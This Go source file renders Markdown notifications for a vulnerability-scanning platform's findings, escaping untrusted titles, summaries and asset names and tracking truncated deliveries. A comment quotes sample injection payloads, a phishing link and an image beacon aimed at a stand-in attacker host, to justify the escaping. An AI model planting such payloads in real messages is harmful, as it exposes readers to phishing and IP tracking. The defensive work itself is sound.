package notify

import (
	"fmt"
	"strings"
)

// This file holds message rendering shared by the "Markdown family" channels
// (DingTalk, WeCom). Feishu uses card JSON, Telegram HTML, email HTML — each
// renders in its own adapter.

// maxAssetsShown is how many assets a message lists at most. A finding can be
// anchored to dozens of assets; listing them all bloats the message with no
// informational value — nobody reads domain #4 onward in an IM.
const maxAssetsShown = 3

// maxSummaryRunes is how far a summary is compressed. An IM message is a
// "prompt to go read the detail", not the report itself; the full content
// lives in the platform.
const maxSummaryRunes = 120

// markdownReservedBytes reserves space for the message head (summary line +
// severity distribution + possible truncation notice) and tail (platform
// link). Whole-message packing deducts this from the budget so head and tail
// are never truncated — once they are, the reader cannot even tell "which
// batch this is, how many items are not shown".
const markdownReservedBytes = 320

// markdownEscape escapes markdown metacharacters.
//
// Why it is mandatory: finding titles, summaries, classes, and asset display
// names all come from **untrusted sources** — titles and summaries come from
// model output (the model reads the tested target's responses), and asset urls
// are full URLs obtained by scanning (including target-controlled query
// strings). Unescaped, a finding titled
//
//	SQL injection at the login endpoint\n[URGENT: click here to verify your account](http://attacker.tld)
//
// renders as a **clickable external link** in a security engineer's
// DingTalk/Feishu; and `![](http://attacker.tld/beacon)` gets fetched by the
// client at render time, effectively announcing "this finding has been seen"
// and leaking the reader's IP. Even benign content — injected bold or quote
// blocks — can push the severe findings below out of the fold.
//
// The escape set covers headings/links/emphasis/lists/quotes/strikethrough —
// the character classes that change structure or produce clickable elements.
// `\` must be handled first, or the backslashes added later get escaped again.
func markdownEscape(s string) string {
	replacer := strings.NewReplacer(
		`\`, `\\`,
		"`", "\\`",
		"*", `\*`,
		"_", `\_`,
		"[", `\[`,
		"]", `\]`,
		"(", `\(`,
		")", `\)`,
		"!", `\!`,
		"#", `\#`,
		">", `\>`,
		"|", `\|`,
		"~", `\~`,
	)
	return replacer.Replace(s)
}

// markdownText compresses untrusted text to a single line and escapes it for
// the markdown body. Single-lining is the other half besides escaping: a
// newline alone can forge a new list item or quote block, which escaped
// characters cannot stop.
func markdownText(s string, maxRunes int) string {
	return markdownEscape(OneLine(s, maxRunes))
}

// markdownTitle returns the message title (the IM platform's title bar / card
// title); its content is the **unescaped original**.
//
// Escaping is deliberately skipped here: the title is shared by renderers in
// four contexts — the markdown body, Telegram's HTML, the Feishu card's
// plain_text, and the generic webhook's JSON plus the email subject. Each
// context has different escaping rules (markdown escaping stuffed into HTML
// leaves visible backslashes; into JSON it pollutes the data), so escaping
// must be each output end's own responsibility; see writeItem /
// feishuItemLines / telegramEscape. Markdown escaping was once added in the
// shared function, and Telegram messages ended up showing visible backslashes
// like `\(1\)`.
func markdownTitle(m Message) string {
	if m.Batch {
		return fmt.Sprintf("Finding summary · %d total", len(m.Items))
	}
	if len(m.Items) == 0 {
		return "Finding notification"
	}
	it := m.Items[0]
	return fmt.Sprintf("[%s] %s", SeverityLabel(it.Severity), OneLine(it.Title(), 0))
}

// markdownBody renders the message body and returns it with the **number of
// items actually written**.
//
// The kept return value is how many items this delivery truly delivered; the
// caller marks only the first kept items as delivered — items kept out by the
// channel's length cap must wait for the next batch rather than being marked
// successful along with the rest. This is exactly the source of "silent
// loss": the message got truncated, but the delivery record says everything
// was delivered, and nothing anywhere shows the second half was never sent.
//
// maxBytes<=0 means no limit.
func markdownBody(m Message, maxBytes int) (string, int) {
	if !m.Batch {
		if len(m.Items) == 0 {
			return "", 0
		}
		var b strings.Builder
		writeItem(&b, m.Items[0], "", true)
		// A single-item message is sent even if over-length (final truncation
		// backstops it): partial information about one finding beats sending
		// nothing.
		return TruncateBytes(b.String(), maxBytes), 1
	}

	footer := ""
	if m.HomeURL != "" {
		footer = fmt.Sprintf("\n[View all on the platform](%s)\n", m.HomeURL)
	}
	kept := packItemCount(m.Items, maxBytes, markdownReservedBytes, footer, byteSize, func(it Item, idx int) string {
		var b strings.Builder
		writeItem(&b, it, fmt.Sprintf("%d. ", idx+1), false)
		return b.String()
	})

	items := m.Items[:kept]
	var b strings.Builder
	b.WriteString(markdownBatchIntro(m, items, len(m.Items)))
	for i, it := range items {
		writeItem(&b, it, fmt.Sprintf("%d. ", i+1), false)
	}
	b.WriteString(footer)
	return TruncateBytes(b.String(), maxBytes), kept
}

// markdownBatchIntro renders the digest message opening: time window, count,
// and severity distribution. With these, the digest recipient can judge
// whether the batch needs immediate handling without opening the platform.
//
// items are the entries that **actually fit**; total is the batch's intended
// total. When the two differ, it must say explicitly "how many items continue
// in the next message" — otherwise the reader assumes the number in the
// header is everything, while the never-sent remainder does not exist
// anywhere in the UI.
func markdownBatchIntro(m Message, items []Item, total int) string {
	var b strings.Builder
	if m.WindowMinutes > 0 {
		fmt.Fprintf(&b, "**%d new findings in the last %d minutes**", total, m.WindowMinutes)
	} else {
		fmt.Fprintf(&b, "**%d new findings**", total)
	}
	if extra := total - len(items); extra > 0 {
		fmt.Fprintf(&b, "(showing the first %d; the remaining %d follow in the next message)", len(items), extra)
	}
	// Show the distribution by severity so the reader spots critical items at
	// a glance. Count only the items **actually included in this message**, so
	// "critical 3" matches what can be counted below.
	counts := map[string]int{}
	for _, it := range items {
		counts[it.Severity]++
	}
	var parts []string
	for _, sev := range []string{"critical", "high", "medium", "low"} {
		if n := counts[sev]; n > 0 {
			parts = append(parts, fmt.Sprintf("%s %d", SeverityLabel(sev), n))
		}
	}
	if len(parts) > 0 {
		b.WriteString("\n" + strings.Join(parts, " · "))
	}
	b.WriteString("\n\n")
	return b.String()
}

// writeItem renders a single finding entry.
//
// prefix carries the digest list's index; single=true renders the full version
// (with summary and detail link), while the digest list renders only a
// one-line summary — otherwise a 50-item digest becomes a long document.
//
// All externally sourced content (title/class/assets/summary) goes through
// markdownText: single-lining + escaping. The detail link is built from the
// admin-configured public_base_url — not untrusted content — and must be a
// clickable link, so it is emitted as-is.
func writeItem(b *strings.Builder, it Item, prefix string, single bool) {
	line := fmt.Sprintf("%s**%s · %s**", prefix, SeverityLabel(it.Severity), markdownText(it.Title(), 0))
	if !single {
		// Digest mode: one line, with assets and a compressed summary
		// appended.
		var extras []string
		if a := assetLine(it.Assets, maxAssetsShown); a != "" {
			extras = append(extras, markdownText(a, 0))
		}
		if it.Summary != "" {
			extras = append(extras, markdownText(it.Summary, 60))
		}
		if len(extras) > 0 {
			line += " — " + strings.Join(extras, " · ")
		}
		b.WriteString(line + "\n")
		return
	}
	b.WriteString(line + "\n")
	if it.IsStatusChange() {
		fmt.Fprintf(b, "**Status change**: %s → %s\n",
			markdownText(StatusLabel(it.FromStatus), 0), markdownText(StatusLabel(it.ToStatus), 0))
	}
	if it.VulnClass != "" && it.VulnClass != it.Title() {
		fmt.Fprintf(b, "**Class**: %s\n", markdownText(it.VulnClass, 0))
	}
	if a := assetLine(it.Assets, maxAssetsShown); a != "" {
		fmt.Fprintf(b, "**Asset**: %s\n", markdownText(a, 0))
	}
	if it.Summary != "" {
		if s := markdownText(it.Summary, maxSummaryRunes); s != "" {
			fmt.Fprintf(b, "**Summary**: %s\n", s)
		}
	}
	if it.DetailURL != "" {
		fmt.Fprintf(b, "[View details](%s)\n", it.DetailURL)
	}
}
